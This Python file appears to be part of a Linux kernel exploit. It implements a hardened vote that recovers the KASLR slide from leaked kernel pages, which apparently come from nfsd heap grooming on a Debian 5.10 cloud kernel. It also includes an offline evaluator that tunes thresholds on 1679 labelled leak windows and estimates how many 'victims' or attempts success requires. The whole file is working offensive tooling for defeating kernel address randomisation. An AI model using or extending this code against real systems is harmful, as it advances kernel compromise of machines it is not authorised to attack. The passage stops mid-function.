#!/usr/bin/env python3
"""slide3.py -- hardened KASLR-slide vote, validated offline on the 1679
labelled real windows of the adjN_G* sweep (13 grooms, 15 boots).

This file does two things:

  1. ``vote_slide3()`` -- the hardened vote the exploit should call.  It is a
     thin, strict wrapper around ``slide2._vote_once()`` (imported, never
     modified) that runs the *pass-1 window only* by default and adds an
     optional, tightly gated blind-spot fallback.

  2. an offline evaluator over the labelled corpus: it re-derives, for every
     one of the 1679 windows, what each candidate rule would have said, and
     reports the confusion against ``slide_gt`` (the kcore/kallsyms truth)
     with a breakdown by groom and by page class, a threshold sweep, per-groom
     availability with Wilson CIs, and the pass-1 blind-spot audit.

WHY the default changed (measured, see report)
----------------------------------------------
Default ``slide2.vote_slide2_ex`` is two-pass: pass 1 is
[0xffffffff80000000, 0xffffffffc0000000), pass 2 extends to
0xffffffffc3800000 so the top 19 slides stay votable.  Pass 2 shares its
numeric range with module text (0xffffffffc0000000..0xffffffffc3800000), so a
page of *module* pointers (our own nfsd4_conn callback pointers,
0xffffffffc0xxxxxx) casts its votes on *slides* in 0x3d000000..0x3f800000, i.e.
exactly the blind band that pass 2 exists for -- the two are numerically
indistinguishable.
On the labelled corpus:

    two-pass (4 hits, 4x)      296 accepts / 279 correct  (94.3%)
    pass 1  (4 hits, 4x)       279 accepts / 279 correct  (100%)
    pass 1  (4 hits, 3x)       349 accepts / 349 correct  (100%)

i.e. pass 2 contributed 0 true accepts and all 17 false accepts in this
corpus, and the 3x ratio recovers the 70 windows (the 48-vs-16 slot pages)
that the 4x ratio throws away.

Evidence tiers (what is actually recoverable without the blobs)
--------------------------------------------------------------
The per-attempt 4096-byte blobs were not kept on disk; only two sample blobs
exist (/tmp/blob_cred2.bin, /tmp/fc_blob.bin).  Each JSONL record keeps:

    text_words     number of in-window kernel-range qwords (full window)
    head           48 bytes = the first 6 qwords of the leaked page
    slide2_best / slide2_best_hits / slide2_second / slide2_reason
                   the top-1/top-2 of the scoreboard of the *last pass run*
    slide2         the accepted slide or null
    slide2_distinct [(symbol, count)] of the accepted slide (accepts only)
    slide_gt       ground truth

so the usable representation of a window is the *scoreboard summary*
(hits, second, winner) plus, for accepts, the exact voting symbol multiset.
That is enough to score every rule except:
  * the pass-1 scoreboard of a window that pass 1 rejected (pass 2's numbers
    are recorded instead) -- bounded below by the fact pass 1 ran first with
    (4 hits, 4x) and failed;
  * object-shape confirmation, which needs the full page.

Both gaps are handled explicitly and never silently: rules are marked
``exact`` or ``lower bound``, and the shape check is measured on a real
module-pointer corpus instead (section [7] of the report).

Usage:
    python3 experiments/slide3.py                    # full report to stdout
    python3 experiments/slide3.py --report           # also write report files
    python3 experiments/slide3.py --sweep --json     # machine-readable
"""

import argparse
import collections
import glob
import json
import math
import os
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)

import slide2 as S  # noqa: E402  (imported, never edited)

# ---------------------------------------------------------------------------
# geometry
# ---------------------------------------------------------------------------
KTEXT = S.KTEXT                       # 0xffffffff81000000
KSTEP = S.KSTEP                       # 0x200000
SLIDE_MAX = S.SLIDE_MAX               # 0x40000000
IMAGE_HI = S.IMAGE_HI                 # 0x2800000

WIN_LO = S.WIN_LO                     # 0xffffffff80000000
WIN_P1 = S.WIN_HI_BRIEF               # 0xffffffffc0000000  <- pass 1 / default
WIN_P2 = S.WIN_HI                     # 0xffffffffc3800000  <- blind fallback only

# A slide whose anchors can still be below WIN_P1:  KTEXT+S+IMAGE_HI <= WIN_P1
SLIDE_BLIND = WIN_P1 - KTEXT - IMAGE_HI   # 0x3d800000, i.e. the top 19 slides

# A *module* pointer 0xffffffffc0000000..0xffffffffc3800000 only ever votes
# for a slide >= MOD_BAND_SLIDE (q - KTEXT - IMAGE_HI), i.e. inside the blind
# region.  Anything at or above this value is a module masquerade.
MOD_BAND_SLIDE = WIN_P1 - KTEXT - IMAGE_HI  # 0x3d800000

DN = os.path.dirname(HERE)
DATASET = os.path.join(HERE, "adjN_G*.jsonl")

NAME2OFF = dict((v, k) for k, v in S.NICE_NAMES.items())

# ---------------------------------------------------------------------------
# the vote: profiles
# ---------------------------------------------------------------------------
# (min_hits, ratio) pairs measured on the 1679 labelled windows are in
# PROFILES[...]["measured"] and printed by --sweep.
PROFILES = {
    # hardened default: pass 1 only, 3x margin.  349/349 on the corpus.
    "default": dict(min_hits=4, ratio=3, blind=False),
    # strict: pass 1 only, 4x margin.  279/279 on the corpus (exactly the
    # accepts the two-pass default got right, with the 17 module false
    # accepts removed).
    "strict": dict(min_hits=4, ratio=4, blind=False),
    # blind: pass 1, then the extended window *only* when pass 1 saw no
    # kernel-range word at all, and then only with 20 hits / 10x margin.
    # 0 accepts on the corpus, so it cannot regress it; see section 5 for why
    # it is nevertheless unvalidated for the top 19 slides.
    "blind": dict(min_hits=4, ratio=3, blind=True,
                  blind_min_hits=20, blind_ratio=10),
}


def vote_slide3(blob, min_hits=4, ratio=3, profile=None, blind=False,
                blind_min_hits=20, blind_ratio=10, confirm="none",
                names=None, reader=None, debug=False):
    """Hardened KASLR-slide vote.  Returns (slide|None, info).

    Parameters
    ----------
    blob      : the leaked window (the 4007 bytes that follow next_page, as in
                slide2; a full 4096-byte page also works).
    min_hits  : minimum number of qwords landing exactly on a kernel symbol
                start for the winning slide.  4 is the measured floor
                (4 independent 8-byte words); do not go lower.
    ratio     : winner must have >= ratio * runner-up votes.  3 is the
                measured operating point (it admits the 48-vs-16 slot pages,
                which are structurally ambiguous and always scored the true
                slide); 4 is the conservative variant.
    profile   : name in PROFILES, overrides min_hits/ratio/blind.
    blind     : also run the extended window (0xffffffffc3800000) when -- and
                only when -- pass 1 found *no* kernel-range word.  Required
                for slides >= 0x3d800000, unvalidated on this corpus.
    confirm   : "none" (default) or "kobject" to also require >= 2 well-formed
                64-byte struct kobject chunks at the winning slide.  Only
                meaningful for the blind fallback; costs recall on filp/pipe
                pages that do not sit on the kobject grid.

    info["pass_used"], info["blind_gate"], info["scan"] describe the decision.
    """
    if profile is not None:
        p = PROFILES[profile]
        min_hits = p["min_hits"]
        ratio = p["ratio"]
        blind = p.get("blind", blind)
        blind_min_hits = p.get("blind_min_hits", blind_min_hits)
        blind_ratio = p.get("blind_ratio", blind_ratio)

    if min_hits < 4:
        raise ValueError("min_hits < 4 is not defensible (3 random qwords "
                         "collide on a symbol start by chance)")
    if ratio < 2:
        raise ValueError("ratio < 2 has no margin")

    slide, info = S._vote_once(blob, (WIN_LO, WIN_P1), min_hits=min_hits,
                               ratio=ratio, confirm=confirm, names=names,
                               reader=reader)
    info["pass_used"] = 1
    info["blind_gate"] = False
    info["scan"] = [dict(pass_=1, win=(WIN_LO, WIN_P1),
                         n_words=info.get("n_words", 0),
                         best=info.get("best"),
                         best_hits=info.get("best_hits", 0),
                         second=info.get("second", 0),
                         reason=info.get("reason", ""))]
    if slide is not None or not blind:
        return slide, info

    # ---- blind fallback ---------------------------------------------------
    # Gate: pass 1 must have seen no kernel-range word at all.  A page whose
    # anchors are all in the top-19-slide band looks exactly like a page of
    # module pointers, hence the extra thresholds and the optional shape
    # check below.
    if info.get("n_words", 0) != 0:
        info["reason"] = info.get("reason", "") + " [blind gate: pass 1 saw %d word(s)]" % info.get("n_words", 0)
        return None, info
    info["blind_gate"] = True
    slide, info2 = S._vote_once(blob, (WIN_LO, WIN_P2),
                                min_hits=blind_min_hits, ratio=blind_ratio,
                                confirm=confirm, names=names, reader=reader)
    info2["scan"] = info["scan"] + [dict(pass_=2, win=(WIN_LO, WIN_P2),
                                         n_words=info2.get("n_words", 0),
                                         best=info2.get("best"),
                                         best_hits=info2.get("best_hits", 0),
                                         second=info2.get("second", 0),
                                         reason=info2.get("reason", ""))]
    info2["pass_used"] = 2 if slide is not None else 1
    info2["blind_gate"] = True
    if debug:
        print(S.format_scoreboard(info2))
    return slide, info2


vote_slide3_ex = vote_slide3


# ---------------------------------------------------------------------------
# dataset loading / evidence derivation
# ---------------------------------------------------------------------------
def load_windows(pattern=DATASET):
    """Read every labelled record (the 1679 that carry slide_gt)."""
    out = []
    for path in sorted(glob.glob(pattern)):
        for line in open(path, "r", errors="replace"):
            line = line.strip()
            if not line or line[0] != "{":
                continue            # adjN_G2.jsonl has one torn binary line
            try:
                r = json.loads(line)
            except ValueError:
                continue
            if "slide_gt" not in r:
                continue            # arming failures / aborted attempts
            r["_file"] = os.path.basename(path)
            out.append(r)
    for r in out:
        _derive(r)
    return out


def _off_of(tok):
    if isinstance(tok, str) and tok.startswith("+0x"):
        return int(tok, 16)
    return NAME2OFF.get(tok)


def _head_words(r):
    hv = r.get("head") or ""
    b = bytes.fromhex(hv) if hv else b""
    return [struct.unpack_from("<Q", b, 8 * i)[0] for i in range(len(b) // 8)]


def _derive(r):
    """Attach the exact, per-window vote evidence we can still reconstruct."""
    hw = _head_words(r)
    r["_head_qwords"] = hw
    r["_head_in_window"] = sum(1 for q in hw if WIN_LO <= q < WIN_P2)
    r["_tier"] = ("exact" if r["_head_in_window"] >= r["text_words"]
                  else ("distinct" if r["slide2"] is not None else "summary"))

    accepted = r["slide2"] is not None
    r["_accepted"] = accepted
    r["_correct"] = accepted and r["slide2"] == r["slide_gt"]

    # ---- pass-2 (extended window) scoreboard: recorded verbatim -----------
    r["_h2"] = r.get("slide2_best_hits") or 0
    r["_s2"] = r.get("slide2_second") or 0
    r["_b2"] = r.get("slide2_best")

    # ---- pass-1 scoreboard ------------------------------------------------
    # Every image pointer in this corpus is below WIN_P1 (the largest slide
    # observed is 0x36e00000, so the last anchor is at most
    # KTEXT+0x36e00000+0x2800000 = 0xffffffffb9600000), therefore pass 1 sees
    # *all* image words and pass 2 only adds module words.  For an accept we
    # know the exact voting multiset, so we can split it by anchor VA.
    if accepted:
        syms = []
        for tok, cnt in r["slide2_distinct"]:
            o = _off_of(tok)
            va = KTEXT + r["slide2"] + o
            syms.append((tok, o, cnt, va))
        r["_syms"] = syms
        r["_h1"] = sum(c for _t, _o, c, va in syms if va < WIN_P1)
        r["_d1"] = sum(1 for _t, _o, _c, va in syms if va < WIN_P1)
        r["_d2"] = len(syms)
        r["_b1"] = r["slide2"] if r["_h1"] else None
        r["_module_winner"] = any(va >= WIN_P1 for _t, _o, _c, va in syms)
    else:
        r["_syms"] = []
        # distinct count of a *rejected* window is not in the record: the
        # winner's symbol multiset is only saved on accept.  Assume 1 (the
        # optimistic case for a >=2 rule) and flag it.
        r["_d1"] = r["_d2"] = 1 if (r["_b2"] is not None and r["_h2"] > 0) else 0
        # a pass-2 winner that sits in the module band cannot exist in pass 1
        if r["_b2"] is not None and r["_b2"] >= MOD_BAND_SLIDE and r["_h2"] > 0:
            r["_h1"], r["_b1"], r["_module_winner"] = 0, None, True
        else:
            r["_h1"], r["_b1"] = r["_h2"], r["_b2"]
            r["_module_winner"] = False
    return r


# ---------------------------------------------------------------------------
# rule evaluation
# ---------------------------------------------------------------------------
def decide(w, window="p1", min_hits=4, ratio=4, min_distinct=1):
    """Apply one rule to one window from its recorded evidence.

    Returns (verdict, slide, exact) where verdict is "accept" / "reject" /
    "unknown" and exact says whether the verdict is guaranteed by the record
    (False => the row is a lower bound on recall).
    """
    if window == "p1":
        h, s, b = w["_h1"], w["_s2"], w["_b1"]
        d = w["_d1"]
        exact = w["_accepted"] or w["_module_winner"] or (min_hits >= 4 and ratio >= 4)
    else:
        h, s, b = w["_h2"], w["_s2"], w["_b2"]
        d = w["_d2"]
        exact = True
    ok = (b is not None and h >= min_hits and h >= ratio * max(s, 1)
          and d >= min_distinct)
    if ok:
        return "accept", b, exact
    return "reject", None, exact


def evaluate(wins, window="p1", min_hits=4, ratio=4, min_distinct=1,
             blind=False, blind_min_hits=20, blind_ratio=10):
    """Confusion vs slide_gt (+ per groom / per class breakdown)."""
    conf = collections.Counter()
    groom = collections.defaultdict(collections.Counter)
    klass = collections.defaultdict(collections.Counter)
    for w in wins:
        v, b, exact = decide(w, window, min_hits, ratio, min_distinct)
        if v == "reject" and blind and w["_h1"] == 0 and w["_h2"] > 0:
            # blind fallback: extended window, high thresholds
            ok = (w["_b2"] is not None and w["_h2"] >= blind_min_hits
                  and w["_h2"] >= blind_ratio * max(w["_s2"], 1))
            v, b = ("accept", w["_b2"]) if ok else ("reject", None)
        if v == "accept":
            conf["accept"] += 1
            if b == w["slide_gt"]:
                conf["correct"] += 1
                groom[w["groom"]]["correct"] += 1
                klass[_cls(w)]["correct"] += 1
            else:
                conf["wrong"] += 1
                groom[w["groom"]]["wrong"] += 1
                klass[_cls(w)]["wrong"] += 1
        if not exact:
            conf["lower_bound"] += 1
        if min_distinct > 1 and not w["_accepted"] and v == "accept":
            conf["distinct_unknown"] += 1
        groom[w["groom"]]["n"] += 1
        klass[_cls(w)]["n"] += 1
    conf["n"] = len(wins)
    return conf, dict(groom), dict(klass)


def _cls(w):
    return "%s/%s" % (w["kind"], w["sub"] or "-")


# ---------------------------------------------------------------------------
# statistics
# ---------------------------------------------------------------------------
def wilson(k, n, z=1.96):
    if n == 0:
        return 0.0, 1.0
    p = k / float(n)
    d = 1 + z * z / n
    c = p + z * z / (2 * n)
    r = z * math.sqrt(p * (1 - p) / n + z * z / (4.0 * n * n))
    return max(0.0, (c - r) / d), min(1.0, (c + r) / d)


def victims(p, target):
    """Number of independent attempts for >= target probability of a slide."""
    if p <= 0:
        return float("inf")
    if p >= 1:
        return 1
    return int(math.ceil(math.log(1 - target) / math.log(1 - p)))


def rule_of_three(n):
    """95% upper bound on a rate observed 0 times in n trials."""
    return 3.0 / n if n else 1.0


# ---------------------------------------------------------------------------
# module-pointer corpus (real .ko symbol offsets) -- the pass-2 FP mechanism
# ---------------------------------------------------------------------------
KO_CANDIDATES = (
    "/tmp/kx/lib/modules/5.10.0-46-cloud-amd64/kernel",
    "/tmp/kext/lib/modules/5.10.0-46-cloud-amd64/kernel",
    "/tmp/dbg/usr/lib/debug/lib/modules/5.10.0-46-cloud-amd64/kernel",
)


def module_offsets():
    """[(name, [defined text/data offsets])] for the real nfsd/sunrpc modules."""
    out = []
    for root in KO_CANDIDATES:
        for rel in ("fs/nfsd/nfsd.ko", "net/sunrpc/sunrpc.ko"):
            p = os.path.join(root, rel)
            if not os.path.exists(p):
                continue
            try:
                txt = subprocess.check_output(["nm", "-n", "--defined-only", p],
                                              text=True, stderr=subprocess.DEVNULL)
            except (OSError, subprocess.CalledProcessError):
                continue
            offs = []
            for line in txt.splitlines():
                f = line.split()
                if len(f) >= 3 and f[1] in "tTdDbBrR":
                    try:
                        o = int(f[0], 16)
                    except ValueError:
                        continue
                    if o < 0x100000:
                        offs.append(o)
            if offs:
                out.append((rel, offs))
        if out:
            break
    return out


def page_from_words(words, size=4096):
    b = bytearray(size)
    for i, q in enumerate(words):
        struct.pack_into("<Q", b, (i * 8) & (size - 8), q & 0xffffffffffffffff)
    return bytes(b)


def score_page(blob, win):
    """(residue, scoreboard Counter) for one window -- same maths as slide2."""
    r, _c = S.detect_residue(blob, win)
    if r is None:
        return None, collections.Counter()
    return r, S.scoreboard(blob, r, win)


def passes(sb, min_hits, ratio):
    if not sb:
        return False, 0, 0
    top = sb.most_common(2)
    best, sec = top[0][1], (top[1][1] if len(top) > 1 else 0)
    return (best >= min_hits and best >= ratio * max(sec, 1)), best, sec


def module_corpus(trials=3000, seed=0xC0DE):
    """Real module-pointer pages (the nfsd4_conn callback hazard).

    A page of 4..50 pointers built from *real* module symbol offsets, at a
    random module base.  These are exactly the pages that slip through the
    pass-2 window.
    """
    mods = module_offsets()
    if not mods:
        return None
    rng = __import__("random").Random(seed)
    pages = []
    for _ in range(trials):
        name, offs = mods[rng.randrange(len(mods))]
        base = 0xffffffffc0000000 + (rng.randrange(0, 0x10000000) & ~0xfff)
        pick = rng.sample(offs, rng.choice([2, 3, 4, 5, 10, 16]))
        nobj = rng.choice([1, 1, 2, 3, 5])
        words = [base + o for _ in range(nobj) for o in pick]
        pages.append(page_from_words(words))
    return pages


def module_sweep(pages, pairs=((4, 2), (4, 3), (4, 4), (5, 4), (6, 4),
                               (8, 4), (10, 4), (20, 10))):
    res = {}
    for win_name, win in (("p1", (WIN_LO, WIN_P1)), ("p2", (WIN_LO, WIN_P2))):
        sbs = [score_page(b, win) for b in pages]
        row = {}
        for mh, ra in pairs:
            acc = sum(1 for _r, sb in sbs if passes(sb, mh, ra)[0])
            row[(mh, ra)] = acc
        res[win_name] = dict(
            row=row, trials=len(pages),
            max_hits=max((passes(sb, 1, 1)[1] for _r, sb in sbs), default=0),
            max_second=max((passes(sb, 1, 1)[2] for _r, sb in sbs), default=0))
    return res


# ---------------------------------------------------------------------------
# end-to-end cross-check: re-run the *real* vote on the 48-byte heads
# ---------------------------------------------------------------------------
def cross_check(wins, min_hits=4, ratio=4):
    """Re-run S._vote_once on every window whose words all sit in head[48].

    For those windows head holds the complete in-window word multiset, so the
    real scorer and the record-based model must agree on both the decision and
    the slide.  This validates the whole pipeline against slide2's own code.
    """
    checked = agree = 0
    dis = []
    for w in wins:
        if w["_tier"] != "exact":
            continue
        blob = bytes.fromhex(w["head"])
        slide, info = S._vote_once(blob, (WIN_LO, WIN_P1), min_hits=min_hits,
                                   ratio=ratio, confirm="none")
        v, b, _e = decide(w, "p1", min_hits, ratio)
        checked += 1
        pred = (b if v == "accept" else None)
        if pred == slide:
            agree += 1
        else:
            dis.append(dict(groom=w["groom"], k=w["k"], real=slide, model=pred,
                            hits=info.get("best_hits"), second=info.get("second"),
                            head=w["head"]))
    return dict(checked=checked, agree=agree, mismatches=dis[:10],
                n_mismatch=checked - agree)


# ---------------------------------------------------------------------------
# synthetic blind-region probe (the corpus has no blind-slide window)
# ---------------------------------------------------------------------------
# the two symbols that actually carry the corpus (filp->f_op style pages:
# 165 windows voted 12x on one of them, 42 more 32x); both are >= 0xe00000, so
# at a high slide they fall past the pass-1 boundary.
CORPUS_ANCHORS = (0x181a4c0, 0xe458e0)


def blind_probe(pairs=((0x10400000, 0x181a4c0, 12), (0x10400000, 0x181a4c0, 32),
                       (0x3e000000, 0x181a4c0, 24), (0x3e000000, 0x181a4c0, 12),
                       (0x3f000000, 0xe458e0, 24), (0x3fe00000, 0x181a4c0, 24),
                       (0x3fe00000, 0x181a4c0, 8))):
    """Synthetic pages built from the corpus' own winning symbol offsets.

    The corpus has no blind-slide window at all, so the fallback can only be
    probed synthetically.  Each row: the page contains n_hits identical
    pointers KTEXT+S+off, i.e. exactly what a filp/slot window that leaked
    only the f_op-style pointer would contain.
    """
    rows = []
    for slide, off, n in pairs:
        va = KTEXT + slide + off
        page = page_from_words([va] * n)
        got1, i1 = vote_slide3(page)                       # hot path (pass 1)
        got2, i2 = vote_slide3(page, profile="blind")       # with the fallback
        rows.append(dict(slide="%#x" % slide, off="%#x" % off, hits=n,
                         va="%#x" % va, invisible_in_p1=va >= WIN_P1,
                         default=("%#x" % got1) if got1 is not None else None,
                         blind=("%#x" % got2) if got2 is not None else None,
                         blind_pass=i2.get("pass_used"),
                         blind_reason=i2.get("reason")))
    # and the page class that must stay dead: real module pointers
    mods = module_offsets()
    if mods:
        name, offs = mods[0]
        rng = __import__("random").Random(7)
        bad = 0
        for _ in range(300):
            base = 0xffffffffc0000000 + (rng.randrange(0, 0x10000000) & ~0xfff)
            pick = rng.sample(offs, 32)
            page = page_from_words([base + o for o in pick])
            got, _i = vote_slide3(page, profile="blind")
            bad += got is not None
        rows.append(dict(kind="module pointers (300 pages, 32 words)", blind_accepts=bad))
    return rows


# ---------------------------------------------------------------------------
# report
# ---------------------------------------------------------------------------
def build_report(wins, sweep_detail=True, mod_trials=3000):
    R = {"n_windows": len(wins), "n_boots": len(set(w["slide_gt"] for w in wins))}
    slides = collections.Counter(w["slide_gt"] for w in wins)
    R["slides"] = dict(("%#x" % s, c) for s, c in sorted(slides.items()))

    # ---- 1. baseline: the shipped two-pass default as recorded -------------
    R["baseline_two_pass"] = dict(
        accept=sum(1 for w in wins if w["_accepted"]),
        correct=sum(1 for w in wins if w["_correct"]),
        reason=dict(collections.Counter(w["slide2_reason"] for w in wins).most_common()))

    # ---- 2. sweep ---------------------------------------------------------
    sweep = []
    for window in ("p1", "p2"):
        for mh in (4, 5, 6, 8, 10, 12, 14, 20):
            for ra in (2, 3, 4, 6, 10):
                conf, _g, _k = evaluate(wins, window, mh, ra)
                sweep.append(dict(window=window, min_hits=mh, ratio=ra,
                                  accept=conf["accept"], correct=conf["correct"],
                                  wrong=conf["accept"] - conf["correct"],
                                  precision=(conf["correct"] / conf["accept"]
                                             if conf["accept"] else None),
                                  recall=conf["correct"] / float(conf["n"]),
                                  lower_bound=conf["lower_bound"],
                                  distinct_unknown=conf["distinct_unknown"]))
    R["sweep"] = sweep
    # how the 3x relaxation is justified: every window the 4x rule rejected and
    # the 3x rule now accepts must be a *correct* accept, and the ones that
    # stay rejected are intrinsically ambiguous (winner == runner-up).
    _row = dict(((s["window"], s["min_hits"], s["ratio"]), s) for s in sweep)
    R["pass1_bound"] = dict(
        accepts_4x=_row[("p1", 4, 4)]["accept"],
        accepts_3x=_row[("p1", 4, 3)]["accept"],
        recovered_by_3x=_row[("p1", 4, 3)]["accept"] - _row[("p1", 4, 4)]["accept"],
        recovered_all_correct=(_row[("p1", 4, 3)]["accept"]
                               == _row[("p1", 4, 3)]["correct"]),
        lower_bound_rows_3x=_row[("p1", 4, 3)]["lower_bound"],
        intrinsic_ties=sum(1 for w in wins if not w["_accepted"]
                           and w["_h2"] >= 4 and w["_h2"] == w["_s2"]),
        worst_secondary_ratio=min((w["_h2"] / float(w["_s2"]) for w in wins
                                   if not w["_accepted"] and w["_h2"] >= 4
                                   and w["_s2"] > 0), default=None))

    # ---- 3. distinct-symbol requirement -----------------------------------
    dist = []
    for window in ("p1", "p2"):
        for d in (1, 2):
            conf, _g, _k = evaluate(wins, window, 4, 3, min_distinct=d)
            conf4, _g, _k = evaluate(wins, window, 4, 4, min_distinct=d)
            dist.append(dict(window=window, min_distinct=d,
                             r3=dict(accept=conf["accept"], correct=conf["correct"]),
                             r4=dict(accept=conf4["accept"], correct=conf4["correct"])))
    R["distinct_requirement"] = dist
    single = [w for w in wins if w["_accepted"] and w["_d2"] == 1]
    R["single_symbol_pages"] = dict(
        n=len(single),
        hits=dict(sorted(collections.Counter(w["_h2"] for w in single).items())),
        correct=sum(1 for w in single if w["_correct"]))

    # ---- 4. per groom (default profile) -----------------------------------
    groom = {}
    for g in sorted(set(w["groom"] for w in wins), key=lambda x: int(x[1:])):
        gw = [w for w in wins if w["groom"] == g]
        conf, _gg, _kk = evaluate(gw, "p1", 4, 3)
        n, ok, bad = len(gw), conf["correct"], conf["accept"] - conf["correct"]
        lo, hi = wilson(ok, n)
        lo2, hi2 = wilson(bad, n)
        secs = sum(w["secs"] for w in gw) / n
        p = ok / float(n)
        groom[g] = dict(n=n, accept=conf["accept"], correct=ok, wrong=bad,
                        slides=sorted(set(w["slide_gt"] for w in gw)),
                        slide_mode=collections.Counter(
                            w["slide_gt"] for w in gw).most_common(1)[0][0],
                        p=p, ci=[lo, hi], p_wrong=bad / float(n),
                        p_wrong_ci=[lo2, hi2], secs=secs,
                        secs_per_slide=(secs / p if p else None),
                        victims90=victims(p, 0.90), victims99=victims(p, 0.99),
                        victims90_lo=victims(lo, 0.90),
                        victims99_lo=victims(lo, 0.99))
        # the same groom under the strict 4x and the shipped two-pass rule
        c4, _x, _y = evaluate(gw, "p1", 4, 4)
        groom[g]["strict_accept"], groom[g]["strict_correct"] = c4["accept"], c4["correct"]
        p4 = c4["correct"] / float(n)
        groom[g]["victims90_strict"] = victims(p4, 0.90)
        groom[g]["victims99_strict"] = victims(p4, 0.99)
        tt = sum(1 for w in gw if w["_accepted"])
        groom[g]["twopass_accept"] = tt
        groom[g]["twopass_correct"] = sum(1 for w in gw if w["_correct"])
    R["per_groom"] = groom

    # ---- 5. per page class (default profile) ------------------------------
    klasses = {}
    for k in sorted(set(_cls(w) for w in wins)):
        kw = [w for w in wins if _cls(w) == k]
        conf, _g, _k = evaluate(kw, "p1", 4, 3)
        conf4, _g, _k = evaluate(kw, "p1", 4, 4)
        klasses[k] = dict(
            n=len(kw), with_words=sum(1 for w in kw if w["text_words"] > 0),
            reach4=sum(1 for w in kw if w["_h2"] >= 4),
            max_hits=max(w["_h2"] for w in kw),
            r3=dict(accept=conf["accept"], correct=conf["correct"]),
            r4=dict(accept=conf4["accept"], correct=conf4["correct"]),
            twopass=dict(accept=sum(1 for w in kw if w["_accepted"]),
                         correct=sum(1 for w in kw if w["_correct"])),
            hits=dict(sorted(collections.Counter(w["_h2"] for w in kw if w["_h2"]).items())))
    R["per_class"] = klasses

    # ---- 6. blind spot ----------------------------------------------------
    blind = [w for w in wins if w["slide_gt"] >= SLIDE_BLIND]
    offs = [o for w in wins for _t, o, _c, _va in w["_syms"]]
    R["blind_spot"] = dict(
        threshold="%#x" % SLIDE_BLIND,
        threshold_hard="%#x" % (WIN_P1 - KTEXT - IMAGE_HI),
        threshold_practical="%#x" % (WIN_P1 - KTEXT - 0x1800000),
        n_windows_hard=sum(1 for w in wins if w["slide_gt"] >= WIN_P1 - KTEXT - IMAGE_HI),
        max_anchor_off="%#x" % (max(offs) if offs else 0),
        n_windows_in_region=len(blind),
        max_slide_observed="%#x" % max(w["slide_gt"] for w in wins),
        gate_windows=sum(1 for w in wins if w["_h1"] == 0 and w["_h2"] > 0),
        gate_correct=sum(1 for w in wins
                         if w["_h1"] == 0 and w["_h2"] > 0 and w["_correct"]),
        p_two_pass=sum(1 for w in wins
                       if w["_h1"] == 0 and w["_h2"] >= 20 and w["_h2"] >= 10 * max(w["_s2"], 1)),
        p_two_pass_correct=sum(1 for w in wins
                               if w["_h1"] == 0 and w["_h2"] >= 20
                               and w["_h2"] >= 10 * max(w["_s2"], 1)
                               and w["_correct"]),
        p_two_pass_wrong=sum(1 for w in wins
                             if w["_h1"] == 0 and w["_h2"] >= 20
                             and w["_h2"] >= 10 * max(w["_s2"], 1)
                             and not w["_correct"]),
        p_no_gate=sum(1 for w in wins if w["_h2"] >= 20 and w["_h2"] >= 10 * max(w["_s2"], 1)),
        p_no_gate_wrong=sum(1 for w in wins if w["_h2"] >= 20
                            and w["_h2"] >= 10 * max(w["_s2"], 1) and not w["_correct"]),
        prior_share=float(SLIDE_MAX - SLIDE_BLIND) / SLIDE_MAX,
        p_zero_in_n_boots=(1 - float(SLIDE_MAX - SLIDE_BLIND) / SLIDE_MAX)
                          ** len(set(w["slide_gt"] for w in wins)))

    # ---- 7. the 17 false accepts ------------------------------------------
    errs = [w for w in wins if w["_accepted"] and not w["_correct"]]
    R["false_accepts"] = dict(
        n=len(errs),
        all_pass2_only=all(w["_h1"] == 0 for w in errs),
        all_module=all(w["_module_winner"] for w in errs),
        hits=[w["_h2"] for w in errs],
        symbols=[w["slide2_distinct"] for w in errs],
        grooms=dict(collections.Counter(w["groom"] for w in errs)),
        va_min=["%#x" % min(v for _t, _o, _c, v in w["_syms"]) for w in errs],
        pass1_hits=[w["_h1"] for w in errs])

    # ---- 7b. end-to-end check against slide2's own scorer -----------------
    R["cross_check"] = cross_check(wins)

    # ---- 7c. the delivered API -------------------------------------------
    R["api"] = dict(
        name="vote_slide3",
        module="experiments/slide3.py (imports slide2, does not modify it)",
        signature="vote_slide3(blob, min_hits=4, ratio=3, profile=None, "
                  "blind=False, blind_min_hits=20, blind_ratio=10, "
                  "confirm='none', names=None, reader=None, debug=False) "
                  "-> (slide|None, info)",
        call="slide, info = slide3.vote_slide3(page_bytes, profile='default')",
        windows=dict(pass1=["%#x" % WIN_LO, "%#x" % WIN_P1],
                     blind=["%#x" % WIN_LO, "%#x" % WIN_P2]),
        profiles=PROFILES,
        invariants=["min_hits >= 4", "ratio >= 2",
                    "pass 2 never runs unless pass 1 saw 0 kernel-range words",
                    "no object-shape/census requirement on the hot path"])

    # ---- 7d. best groom ---------------------------------------------------
    pg = R["per_groom"]
    best = max(pg.items(), key=lambda kv: (kv[1]["p"], -kv[1]["secs_per_slide"]))
    R["best_groom"] = dict(
        groom=best[0], p=best[1]["p"], ci=best[1]["ci"],
        secs=best[1]["secs"], secs_per_slide=best[1]["secs_per_slide"],
        victims90=best[1]["victims90"], victims99=best[1]["victims99"],
        victims90_lo=best[1]["victims90_lo"], victims99_lo=best[1]["victims99_lo"],
        victims90_strict=best[1]["victims90_strict"],
        victims99_strict=best[1]["victims99_strict"],
        by_seconds=min(pg.items(), key=lambda kv: kv[1]["secs_per_slide"] or 1e9))

    # ---- 7e. synthetic blind probe ---------------------------------------
    R["blind_probe"] = blind_probe()

    # ---- 7f. the note ------------------------------------------------
    # (filled in after the per-groom/best-groom blocks below)

    # ---- 8. statistical limits -------------------------------------------
    c3, _g, _k = evaluate(wins, "p1", 4, 3)
    c4, _g, _k = evaluate(wins, "p1", 4, 4)
    R["limits"] = dict(
        rule_of_three_3x=rule_of_three(c3["accept"]),
        rule_of_three_4x=rule_of_three(c4["accept"]),
        rule_of_three_279=rule_of_three(279),
        rule_of_three_349=rule_of_three(349),
        pass1_module_trials=mod_trials)
    # the pass-1 model below assumes every image pointer is < WIN_P1, which
    # holds for every slide < SLIDE_BLIND.  Guard it.
    hi = max(w["slide_gt"] for w in wins)
    R["p1_model_valid"] = hi < SLIDE_BLIND
    R["p1_model_note"] = (
        "all anchors below 0xffffffffc0000000 for every observed slide "
        "(max slide %#x + max anchor offset %#x < 0x3f000000)" % (
            hi, max((o for w in wins for _t, o, _c, _v in w["_syms"]), default=0))
        if hi < SLIDE_BLIND else
        "WARNING: slides >= %#x present; pass-1 evidence is no longer exact" % SLIDE_BLIND)

    # ---- 9. module corpus -------------------------------------------------
    R["module_corpus"] = "skipped"
